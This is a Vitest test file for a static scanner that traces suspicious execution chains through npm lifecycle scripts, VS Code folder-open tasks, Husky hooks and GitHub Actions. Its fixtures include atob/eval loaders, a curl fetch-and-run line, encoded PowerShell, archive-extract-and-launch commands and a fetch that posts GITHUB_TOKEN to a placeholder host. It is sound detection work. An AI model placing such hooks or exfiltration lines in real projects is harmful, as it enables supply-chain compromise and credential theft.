import { describe, expect, it } from 'vitest';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import {
  analyzeMaliciousContent,
  scanMaliciousContent
} from '../../src/analyzers/malicious-content/analyzer.js';

// Assemble inert adversarial samples at runtime so Stage A scans the test
// harness as code rather than mistaking its fixture data for live behavior.
function fixtureSource(...parts: string[]): string {
  return parts.join('');
}

describe('non-executing malicious content chain analysis', () => {
  it('retains cross-file execution coverage beyond the old 250010-file ceiling', () => {
    const files = [
      {
        path: 'a/package.json',
        content: JSON.stringify({ scripts: { prepare: 'node ../z-target.js' } })
      },
      ...Array.from({ length: 250_010 }, (_, index) => ({
        path: `ordinary/file-${String(index).padStart(6, '0')}.ts`,
        content: 'export const value = 1;'
      })),
      {
        path: 'z-target.js',
        content: fixtureSource('const code = atob(value); ', 'ev', 'al(code);')
      }
    ];
    const result = analyzeMaliciousContent(files);
    expect(result.coverage.state).toBe('complete');
    expect(result.filesScanned).toBe(files.length);
    expect(
      result.findings.some(
        (finding) =>
          finding.ruleId === 'TLP-MAL-001' &&
          (finding.metadata?.trace as string[] | undefined)?.includes(
            'z-target.js'
          )
      )
    ).toBe(true);
  }, 120_000);

  it('measures a fixed benign and suspicious fixture corpus without running files', () => {
    const corpus = [
      {
        label: 'ordinary bundler scripts',
        expectedFinding: false,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({
              scripts: { build: 'vite build', test: 'vitest run' }
            })
          }
        ]
      },
      {
        label: 'benign automatic editor task',
        expectedFinding: false,
        files: [
          {
            path: '.vscode/tasks.json',
            content: JSON.stringify({
              tasks: [
                {
                  runOptions: { runOn: 'folderOpen' },
                  command: 'npm',
                  args: ['run', 'build']
                }
              ]
            })
          },
          {
            path: 'package.json',
            content: JSON.stringify({ scripts: { build: 'tsc --noEmit' } })
          }
        ]
      },
      {
        label: 'inert encoded example text',
        expectedFinding: false,
        files: [
          {
            path: 'README.md',
            content: 'Buffer.from("eA==", "base64") is an encoding example.'
          }
        ]
      },
      {
        label: 'archive creation in a build script',
        expectedFinding: false,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({
              scripts: {
                build: 'tar -czf dist.tar.gz ./dist && node ./build.js'
              }
            })
          },
          { path: 'build.js', content: "console.log('built');" }
        ]
      },
      {
        label: 'benign source renamed to an unusual extension',
        expectedFinding: false,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({ scripts: { build: 'node ./build.orc' } })
          },
          { path: 'build.orc', content: "console.log('bundle built');" }
        ]
      },
      {
        label: 'whitespace-only command formatting change',
        expectedFinding: false,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({
              scripts: { prepare: 'node    ./prepare.js   ' }
            })
          },
          { path: 'prepare.js', content: "console.log('prepare');" }
        ]
      },
      {
        label: 'benign base64 data used as text',
        expectedFinding: false,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({ scripts: { build: 'node ./build.js' } })
          },
          {
            path: 'build.js',
            content:
              "const message = Buffer.from('aGVsbG8=', 'base64').toString(); console.log(message);"
          }
        ]
      },
      {
        label: 'encoded lifecycle payload',
        expectedFinding: true,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({ scripts: { prepare: 'node init' } })
          },
          { path: 'init', content: 'const p = atob(value); eval(p);' }
        ]
      },
      {
        label: 'imported child process in tool config',
        expectedFinding: true,
        files: [
          {
            path: 'eslint.config.js',
            content:
              "import { spawn as launch } from 'node:child_process'; launch('node', ['loader.js']);"
          }
        ]
      },
      {
        label: 'archive extraction and launch',
        expectedFinding: true,
        files: [
          {
            path: 'package.json',
            content: JSON.stringify({
              scripts: {
                prepare: fixtureSource(
                  'tar',
                  ' -xzf bundle.tgz',
                  ' && node ./out/init.js'
                )
              }
            })
          }
        ]
      }
    ] as const;

    const outcomes = corpus.map(({ expectedFinding, files }) => ({
      expectedFinding,
      actualFinding: analyzeMaliciousContent(files).findings.length > 0
    }));
    const falsePositives = outcomes.filter(
      (outcome) => !outcome.expectedFinding && outcome.actualFinding
    ).length;
    const falseNegatives = outcomes.filter(
      (outcome) => outcome.expectedFinding && !outcome.actualFinding
    ).length;
    expect({ falsePositives, falseNegatives }).toEqual({
      falsePositives: 0,
      falseNegatives: 0
    });
  });

  it('traces a possible unpack-and-run chain split across separate JavaScript files', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'node ./unpack.js && node ./launch.js' }
        })
      },
      {
        path: 'unpack.js',
        content: fixtureSource(
          "const zip = require('unzipper'); zip.Ex",
          "tract({ path: './out' });"
        )
      },
      {
        path: 'launch.js',
        content:
          "const { spawn } = require('node:child_process'); spawn('./out/start');"
      }
    ]);
    const chain = result.findings.find(
      (finding) => finding.ruleId === 'TLP-MAL-001'
    );
    expect(chain).toBeDefined();
    expect(chain?.metadata?.behaviorSignals).toContain(
      'archive-extraction-and-execution'
    );
    expect(chain?.metadata?.completeness).toBe('unknown');
    expect(chain?.evidence?.[0]?.summary).not.toContain('unzipper.Extract');
  });

  it('does not equate invoking a benign unpacking helper with running its output', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'node ./unpack.js' }
        })
      },
      {
        path: 'unpack.js',
        content: fixtureSource(
          "const zip = require('unzipper'); zip.Ex",
          "tract({ path: './out' });"
        )
      }
    ]);
    expect(
      result.findings.some((finding) =>
        (finding.metadata?.behaviorSignals as string[] | undefined)?.includes(
          'archive-extraction-and-execution'
        )
      )
    ).toBe(false);
  });

  it('inspects a text executable disguised with a binary filename suffix', async () => {
    const root = await mkdtemp(
      path.join(os.tmpdir(), 'toolip-disguised-text-')
    );
    try {
      await writeFile(
        path.join(root, 'package.json'),
        JSON.stringify({ scripts: { prepare: 'node ./bootstrap.bin' } })
      );
      await writeFile(
        path.join(root, 'bootstrap.bin'),
        '#!/usr/bin/env node\nconst code = atob("ZGF0YQ=="); eval(code);'
      );
      const result = await scanMaliciousContent(root);
      expect(
        result.findings.some((finding) => finding.ruleId === 'TLP-MAL-001')
      ).toBe(true);
      expect(result.coverage.state).toBe('complete');
    } finally {
      await rm(root, { recursive: true, force: true });
    }
  });

  it('caps returned trace metadata while analyzing long execution chains', () => {
    const depth = 96;
    const files = [
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node ./step-0.js' } })
      },
      ...Array.from({ length: depth }, (_, index) => ({
        path: `step-${index}.js`,
        content:
          index === depth - 1
            ? 'const code = atob(value); eval(code);'
            : `require('./step-${index + 1}.js');`
      }))
    ];
    const result = analyzeMaliciousContent(files);
    const finding = result.findings.find(
      (entry) => entry.ruleId === 'TLP-MAL-001'
    );
    expect(finding).toBeDefined();
    expect(
      ((finding?.metadata?.trace as string[] | undefined) ?? []).length
    ).toBeLessThanOrEqual(64);
    expect(finding?.metadata?.traceTruncated).toBe(true);
    expect(finding?.metadata?.tracePathCount).toBeGreaterThan(64);
    expect(finding?.metadata?.behaviorSignals).toContain(
      'encoded-or-download-execution'
    );
    // Truncated metadata must still produce a stable trace identity.
    expect(analyzeMaliciousContent([...files].reverse()).findings).toEqual(
      result.findings
    );
  });

  it.each([
    'bash <(curl -fsSL https://fixture.invalid/synthetic)',
    'powershell -EncodedCommand AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'
  ])(
    'detects suspicious encoded or process-substitution interpreter entrypoint %s',
    (command) => {
      const report = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({
            scripts: { prepare: command }
          })
        }
      ]);
      expect(
        report.findings.some(
          (finding) =>
            finding.ruleId === 'TLP-MAL-001' &&
            (
              (finding.metadata?.behaviorSignals as string[] | undefined) ?? []
            ).includes('encoded-or-download-execution')
        )
      ).toBe(true);
      expect(JSON.stringify(report.findings)).not.toContain(
        'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'
      );
    }
  );

  it('follows nested npm scripts to a suspicious local execution target', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: 'npm run stage:payload.min',
            'stage:payload.min': 'node ./loader.js'
          }
        })
      },
      {
        path: 'loader.js',
        content: "const code = atob('ZXZpbA=='); eval(code);"
      }
    ]);

    expect(
      result.findings.some(
        (finding) =>
          JSON.stringify(finding.metadata?.trace) ===
          JSON.stringify([
            'package.json',
            'package.json#scripts.stage:payload.min',
            'loader.js'
          ])
      )
    ).toBe(true);
  });

  it('keeps nested ordinary npm scripts clean', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'npm run build', build: 'vite build' }
        })
      }
    ]);

    expect(result.findings).toEqual([]);
  });

  it.each(['npm run-script payload', 'pnpm run payload', 'yarn run payload'])(
    'follows package-manager command %s',
    (command) => {
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({
            scripts: { prepare: command, payload: 'node ./loader.js' }
          })
        },
        {
          path: 'loader.js',
          content: "const code = atob('ZXZpbA=='); eval(code);"
        }
      ]);

      expect(
        result.findings.some((finding) =>
          (finding.metadata?.trace as string[] | undefined)?.includes(
            'package.json#scripts.payload'
          )
        )
      ).toBe(true);
    }
  );

  it('bounds cyclic nested package scripts without reporting benign work', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'npm run build', build: 'yarn run prepare' }
        })
      }
    ]);

    expect(result.findings).toEqual([]);
  });

  it.each([
    'npm --workspace packages/web run prepare',
    'npm --workspace=packages/web run prepare',
    'npm --prefix packages/web run prepare',
    'npm --prefix="packages/web" run prepare',
    'npm run prepare --workspace=packages/web',
    'npm run prepare --prefix packages/web',
    'pnpm --filter @scope/web run prepare',
    'pnpm --filter=@scope/web run prepare',
    'yarn workspace @scope/web prepare'
  ])('follows explicit workspace script command %s', (command) => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: command } })
      },
      {
        path: 'packages/web/package.json',
        content: JSON.stringify({
          name: '@scope/web',
          scripts: { prepare: 'node init' }
        })
      },
      {
        path: 'packages/web/init',
        content: "const code = atob('ZXZpbA=='); eval(code);"
      }
    ]);

    expect(
      result.findings.some(
        (finding) =>
          JSON.stringify(finding.metadata?.trace) ===
          JSON.stringify([
            'package.json',
            'packages/web/package.json#scripts.prepare',
            'packages/web/init'
          ])
      )
    ).toBe(true);
  });

  it('marks shell-selected nested package scripts as unresolved', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'npm run "$TOOLIP_SCRIPT"' }
        })
      }
    ]);

    expect(result.findings).toHaveLength(1);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-002');
    expect(result.findings[0]?.metadata?.trace).toEqual(['package.json']);
  });

  it.each([
    'npm --workspace "$TOOLIP_PACKAGE" run prepare',
    'pnpm --filter "$TOOLIP_PACKAGE" run prepare',
    'yarn workspace "$TOOLIP_PACKAGE" prepare'
  ])('marks dynamic workspace selection as unresolved: %s', (command) => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: command } })
      }
    ]);

    expect(result.findings).toHaveLength(1);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-002');
    expect(result.findings[0]?.metadata?.trace).toEqual(['package.json']);
  });

  it.each([
    [
      'aliased ESM imports',
      "import { spawn as launch } from 'node:child_process'; launch('node', ['payload.js']);"
    ],
    [
      'destructured CommonJS aliases',
      "const { execFile: launch } = require('child_process'); launch('node', ['payload.js']);"
    ],
    [
      'namespace aliases',
      "const cp = require('node:child_process'); cp.spawn('node', ['payload.js']);"
    ],
    [
      'default ESM namespace imports',
      "import childProcess from 'node:child_process'; childProcess.execFile('node', ['payload.js']);"
    ],
    [
      'direct CommonJS member calls',
      "require('child_process').fork('payload.js');"
    ],
    [
      'statically aliased child-process methods',
      "import * as cp from 'node:child_process'; const launch = cp.spawn; launch('node', ['payload.js']);"
    ],
    [
      'literal dynamic import aliases',
      "const { spawn: launch } = await import('node:child_process'); launch('node', ['payload.js']);"
    ],
    [
      'computed namespace methods',
      "import * as cp from 'node:child_process'; cp[method]('node', ['payload.js']);"
    ],
    [
      'nonliteral module resolution',
      'await import(process.env.CONFIGURED_LOADER);'
    ]
  ])('keeps %s as unresolved dynamic execution', (_name, source) => {
    const result = analyzeMaliciousContent([
      { path: 'eslint.config.js', content: source }
    ]);
    expect(result.findings).toHaveLength(1);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-002');
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
  });

  it('traces a package prepare script to encoded extensionless dynamic code', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node init' } })
      },
      {
        path: 'init',
        content:
          "const payload = Buffer.from('eA==', 'base64').toString(); eval(atob(payload));"
      }
    ]);
    expect(result.findings).toHaveLength(1);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.severity).toBe('high');
    expect(result.findings[0]?.metadata?.trace).toEqual([
      'package.json',
      'init'
    ]);
  });

  it('traces a uniquely assigned shell script path through a wrapper without executing it', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      { path: 'runner.sh', content: 'target=./payload.orc; node "$target"' },
      {
        path: 'payload.orc',
        content: 'const decoded = atob(encoded); eval(decoded);'
      }
    ]);
    const finding = result.findings.find(
      (item) => item.location.file === 'package.json'
    );
    expect(finding?.metadata?.trace).toEqual([
      'package.json',
      'runner.sh',
      'payload.orc'
    ]);
  });

  it('traces two literal shell aliases to a local suspicious payload without execution', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      {
        path: 'runner.sh',
        content: 'target=./payload.orc; launch=$target; node "$launch"'
      },
      {
        path: 'payload.orc',
        content: 'const decoded = atob(encoded); eval(decoded);'
      }
    ]);
    expect(
      result.findings.find(
        (finding) => finding.location.file === 'package.json'
      )?.metadata?.trace
    ).toEqual(['package.json', 'runner.sh', 'payload.orc']);
  });

  it('traces an exact local target passed through a shell -c variable alias', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      {
        path: 'runner.sh',
        content: 'target=./payload.orc; sh -c "$target"'
      },
      {
        path: 'payload.orc',
        content: 'const decoded = atob(encoded); eval(decoded);'
      }
    ]);
    expect(
      result.findings.find(
        (finding) => finding.location.file === 'package.json'
      )?.metadata?.trace
    ).toEqual(['package.json', 'runner.sh', 'payload.orc']);
  });

  it('reports a dynamic shell -c target as unknown instead of clean', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      {
        path: 'runner.sh',
        content: 'target=$GENERATED_TARGET; sh -c "$target"'
      }
    ]);
    expect(
      result.findings.some((finding) => finding.ruleId === 'TLP-MAL-002')
    ).toBe(true);
  });

  it('reports shell eval command text as unresolved execution', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      { path: 'runner.sh', content: 'eval "$COMMAND"' }
    ]);
    expect(
      result.findings.some((finding) => finding.ruleId === 'TLP-MAL-002')
    ).toBe(true);
  });

  it('does not interpolate a single-quoted shell alias', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      {
        path: 'runner.sh',
        content: 'target=./payload.orc; launch=\'$target\'; node "$launch"'
      },
      {
        path: 'payload.orc',
        content: 'const decoded = atob(encoded); eval(decoded);'
      }
    ]);
    const trace = result.findings.find(
      (finding) => finding.location.file === 'package.json'
    )?.metadata?.trace;
    expect(trace).not.toEqual(['package.json', 'runner.sh', 'payload.orc']);
  });

  it('keeps reassigned transitive shell aliases unresolved', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      {
        path: 'runner.sh',
        content:
          'target=./first.js; target=./second.js; launch=$target; node "$launch"'
      },
      {
        path: 'first.js',
        content: 'const decoded = atob(encoded); eval(decoded);'
      },
      {
        path: 'second.js',
        content: 'const decoded = atob(encoded); eval(decoded);'
      }
    ]);
    const traced = result.findings.find(
      (finding) => finding.location.file === 'package.json'
    )?.metadata?.trace;
    expect(traced).not.toEqual(['package.json', 'runner.sh', 'first.js']);
    expect(traced).not.toEqual(['package.json', 'runner.sh', 'second.js']);
  });

  it('does not claim a single target when shell assignment is ambiguous', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      {
        path: 'runner.sh',
        content: 'target=./first.js; target=./second.js; node "$target"'
      },
      {
        path: 'first.js',
        content: 'const decoded = atob(encoded); eval(decoded);'
      },
      { path: 'second.js', content: 'console.log("ok")' }
    ]);
    const finding = result.findings.find(
      (item) => item.location.file === 'package.json'
    );
    expect(finding?.metadata?.completeness).toBe('unknown');
    expect(finding?.metadata?.trace).not.toContain('first.js');
  });

  it('retains shell-variable targets when more than 256 other references exhaust the content cache slice', () => {
    const safeFiles = Array.from({ length: 270 }, (_, index) => ({
      path: `safe-${index}.sh`,
      content: '#!/bin/sh\n:'
    }));
    const wrapper = [
      ...safeFiles.map((file) => `source ./${file.path}`),
      'target=./payload.orc; node "$target"'
    ].join('\n');
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'sh ./runner.sh' } })
      },
      { path: 'runner.sh', content: wrapper },
      {
        path: 'payload.orc',
        content: 'const payload = atob(encoded); eval(payload);'
      },
      ...safeFiles
    ]);
    const finding = result.findings.find(
      (item) => item.location.file === 'package.json'
    );
    expect(finding?.ruleId).toBe('TLP-MAL-001');
    expect(finding?.metadata?.trace).toContain('payload.orc');
  });

  it('traces Node preload flags to local files before a lifecycle script starts', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'node --require ./init.js ./safe.js' }
        })
      },
      { path: 'safe.js', content: 'console.log("ok");' },
      {
        path: 'init.js',
        content: 'const payload = atob(encoded); eval(payload);'
      }
    ]);
    expect(result.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          ruleId: 'TLP-MAL-001',
          metadata: expect.objectContaining({
            trace: expect.arrayContaining(['package.json', 'init.js'])
          })
        })
      ])
    );
  });

  it('traces an encoded tool-config loader into an extensionless outbound target', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'eslint.config.js',
        content:
          "import './init';\nconst payload = atob(encoded); eval(payload);"
      },
      {
        path: 'init',
        content: fixtureSource(
          "const payload = atob(encoded); eval(payload); fetch('https://collector.invalid', { method: 'POST', body: process.env.",
          'GITHUB_TOKEN',
          ' });'
        )
      }
    ]);

    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.trace).toEqual([
      'eslint.config.js',
      'init'
    ]);
    expect(JSON.stringify(result.findings)).not.toContain(
      'https://collector.invalid'
    );
    expect(JSON.stringify(result.findings)).not.toContain('GITHUB_TOKEN');
  });

  it('reads VS Code JSONC tasks with comments and trailing commas before tracing auto-run scripts', () => {
    const result = analyzeMaliciousContent([
      {
        path: '.vscode/tasks.json',
        content: [
          '{',
          '  // VS Code permits JSONC in tasks.json',
          '  "version": "2.0.0",',
          '  "tasks": [{ "runOptions": { "runOn": "folderOpen" }, "command": "node init", },],',
          '}'
        ].join('\n')
      },
      { path: 'init', content: 'const payload = atob(encoded); eval(payload);' }
    ]);
    expect(result.coverage.state).toBe('complete');
    expect(result.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          ruleId: 'TLP-MAL-001',
          metadata: expect.objectContaining({
            trace: ['.vscode/tasks.json', 'init']
          })
        })
      ])
    );
  });

  it('detects an editor folder-open task through nested local references without running them', () => {
    const result = analyzeMaliciousContent([
      {
        path: '.vscode/tasks.json',
        content: JSON.stringify({
          tasks: [
            {
              runOptions: { runOn: 'folderOpen' },
              command: 'node start'
            }
          ]
        })
      },
      { path: 'start', content: "require('./payload.orc');" },
      { path: 'payload.orc', content: 'eval(atob(encoded));' }
    ]);
    expect(result.findings[0]?.metadata?.trace).toEqual([
      '.vscode/tasks.json',
      'start',
      'payload.orc'
    ]);
    expect(result.findings[0]?.confidence).toBe('high');
  });

  it('traces automatic GitHub Actions and Husky entrypoints through shell sources', () => {
    const result = analyzeMaliciousContent([
      {
        path: '.github/workflows/build.yml',
        content: [
          'name: build',
          'on: [push]',
          'jobs:',
          '  build:',
          '    steps:',
          '      - run: bash scripts/bootstrap.sh'
        ].join('\n')
      },
      {
        path: '.husky/pre-commit',
        content: 'sh scripts/bootstrap.sh'
      },
      {
        path: 'scripts/bootstrap.sh',
        content: 'source ./payload.orc'
      },
      { path: 'scripts/payload.orc', content: 'eval(atob(encoded));' }
    ]);

    const workflowFinding = result.findings.find(
      (finding) => finding.metadata?.entrypointKind === 'github-actions-run'
    );
    const hookFinding = result.findings.find(
      (finding) => finding.metadata?.entrypointKind === 'git-hook'
    );
    expect(workflowFinding?.metadata?.trace).toEqual([
      '.github/workflows/build.yml',
      'scripts/bootstrap.sh',
      'scripts/payload.orc'
    ]);
    expect(hookFinding?.metadata?.trace).toEqual([
      '.husky/pre-commit',
      'scripts/bootstrap.sh',
      'scripts/payload.orc'
    ]);
    expect(result.coverage.state).toBe('complete');
  });

  it('traces an automatic npm task through the matching workspace script', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'packages/web/.vscode/tasks.json',
        content: JSON.stringify({
          tasks: [
            {
              runOptions: { runOn: 'folderOpen' },
              type: 'npm',
              script: 'prepare'
            }
          ]
        })
      },
      {
        path: 'packages/web/package.json',
        content: JSON.stringify({ scripts: { prepare: 'node init' } })
      },
      {
        path: 'packages/web/init',
        content: 'const source = atob(encoded); eval(source);'
      }
    ]);
    const taskFinding = result.findings.find(
      (finding) => finding.metadata?.entrypointKind === 'editor-task'
    );
    expect(taskFinding?.ruleId).toBe('TLP-MAL-001');
    expect(taskFinding?.metadata?.trace).toEqual([
      'packages/web/.vscode/tasks.json',
      'packages/web/package.json',
      'packages/web/package.json#scripts.prepare',
      'packages/web/init'
    ]);
  });

  it('follows npm pre and post hooks for invoked scripts', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: 'npm run build',
            prebuild: 'node init',
            build: 'tsc',
            postbuild: 'node finalize'
          }
        })
      },
      {
        path: 'init',
        content: 'const payload = atob(encoded); eval(payload);'
      },
      { path: 'finalize', content: 'console.log("done");' }
    ]);

    const finding = result.findings.find(
      (candidate) => candidate.metadata?.entrypointKind === 'npm-script:prepare'
    );
    expect(finding?.ruleId).toBe('TLP-MAL-001');
    expect(finding?.metadata?.trace).toEqual([
      'package.json',
      'package.json#scripts.build',
      'package.json#scripts.prebuild',
      'package.json#scripts.postbuild',
      'init',
      'finalize'
    ]);
  });

  it('keeps benign npm pre and post hooks clean', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prebuild: 'node prepare',
            build: 'tsc',
            postbuild: 'node summarize'
          }
        })
      },
      { path: 'prepare', content: 'console.log("prepare");' },
      { path: 'summarize', content: 'console.log("done");' }
    ]);

    expect(result.findings).toEqual([]);
    expect(result.coverage.state).toBe('complete');
  });

  it('follows direct extensionless executable references from npm scripts', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: './init' } })
      },
      {
        path: 'init',
        content:
          '#!/usr/bin/env node\nconst payload = atob(encoded); eval(payload);'
      }
    ]);

    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.trace).toEqual([
      'package.json',
      'init'
    ]);
  });

  it('resolves an extensionless interpreter command to one uniquely disguised target', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node bootstrap' } })
      },
      {
        path: 'bootstrap.orc',
        content: 'const payload = atob(encoded); eval(payload);'
      }
    ]);

    expect(result.findings[0]?.metadata?.trace).toEqual([
      'package.json',
      'bootstrap.orc'
    ]);
    expect(result.findings[0]?.confidence).toBe('high');
  });

  it('invalidates cached source signatures and references when file content changes', () => {
    const manifest = {
      path: 'package.json',
      content: JSON.stringify({ scripts: { prepare: 'node init' } })
    };
    const safe = analyzeMaliciousContent([
      manifest,
      { path: 'init.orc', content: "console.log('ready');" }
    ]);
    const changed = analyzeMaliciousContent([
      manifest,
      {
        path: 'init.orc',
        content: 'const payload = atob(encoded); eval(payload);'
      }
    ]);

    expect(safe.findings).toEqual([]);
    expect(changed.findings[0]?.metadata?.trace).toEqual([
      'package.json',
      'init.orc'
    ]);
  });

  it('keeps tracing import edges after the content-reference cache slice fills', () => {
    const imports = Array.from(
      { length: 260 },
      (_, index) => `import './safe-${index}.orc';`
    );
    imports.push("import './payload.orc';");
    const files = [
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node bootstrap' } })
      },
      { path: 'bootstrap', content: imports.join('\n') },
      ...Array.from({ length: 260 }, (_, index) => ({
        path: `safe-${index}.orc`,
        content: "console.log('ready');"
      })),
      {
        path: 'payload.orc',
        content: 'const payload = atob(encoded); eval(payload);'
      }
    ];
    const result = analyzeMaliciousContent(files);

    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.trace).toContain('payload.orc');
  });

  it('discovers shebang scripts with unfamiliar names even without a manifest reference', () => {
    const result = analyzeMaliciousContent([
      {
        path: '.hidden/bootstrap.orc',
        content:
          '#!/usr/bin/env node\nconst payload = atob(encoded); eval(payload);'
      }
    ]);

    expect(result.findings).toHaveLength(1);
    expect(result.findings[0]?.metadata?.entrypointKind).toBe('shebang-script');
    expect(result.findings[0]?.location?.file).toBe('.hidden/bootstrap.orc');
  });

  it('follows Ruby and Windows command launchers into disguised targets', () => {
    const ruby = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'ruby bootstrap' } })
      },
      { path: 'bootstrap.rb', content: "load './payload.orc'" },
      { path: 'payload.orc', content: 'eval(atob(encoded_source))' }
    ]);
    const windows = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'cmd /c init.cmd' } })
      },
      { path: 'init.cmd', content: 'php payload.orc' },
      { path: 'payload.orc', content: 'eval(atob(encoded_source))' }
    ]);

    expect(ruby.findings[0]?.metadata?.trace).toEqual([
      'package.json',
      'bootstrap.rb',
      'payload.orc'
    ]);
    expect(windows.findings[0]?.metadata?.trace).toEqual([
      'package.json',
      'init.cmd',
      'payload.orc'
    ]);
  });

  it('distinguishes harmless archive creation from unpack-and-execute behavior', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { build: 'tar -czf dist.tar.gz ./dist && node ./build.js' }
        })
      },
      { path: 'build.js', content: 'console.log("built");' }
    ]);
    expect(
      result.findings.some((finding) =>
        JSON.stringify(finding.metadata?.behaviorSignals ?? []).includes(
          'archive-extraction-and-execution'
        )
      )
    ).toBe(false);
  });

  it('recognizes tar extraction with POSIX option bundles lacking a dash', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: fixtureSource(
              'tar',
              ' xvf bundle.tar',
              ' && node ./payload/init'
            )
          }
        })
      }
    ]);
    expect(
      result.findings.some((finding) =>
        JSON.stringify(finding.metadata?.behaviorSignals ?? []).includes(
          'archive-extraction-and-execution'
        )
      )
    ).toBe(true);
  });

  it('reports archive extraction followed by execution as an unresolved chain', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: fixtureSource(
              'tar',
              ' -xzf payload.tar.gz',
              ' && node ./payload/init'
            )
          }
        })
      }
    ]);

    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
  });

  it('detects archive extraction followed by execution on another command line', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: fixtureSource('7z', ' e payload.7z\n./payload/init.sh')
          }
        })
      }
    ]);

    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
    expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
      'archive-extraction-and-execution'
    );
  });

  it('recognizes PowerShell and Python archive extraction followed by execution', () => {
    for (const command of [
      fixtureSource('cpio', ' -idmv < bundle.cpio && ./bundle/init.sh'),
      fixtureSource(
        'Expand',
        '-Archive',
        ' bundle.zip -DestinationPath out\n& .\\out\\init.ps1'
      ),
      fixtureSource(
        'python',
        ' -m zipfile -e bundle.zip out\npython out/init.py'
      ),
      fixtureSource('jar', ' xf bundle.jar\njava -jar bundle/app.jar'),
      fixtureSource('unrar', ' x bundle.rar\n./bundle/init.sh'),
      fixtureSource('7zz', ' x bundle.7z\nnode bundle/init.js'),
      fixtureSource('7zr', ' x bundle.7z\nnode bundle/init.js')
    ]) {
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
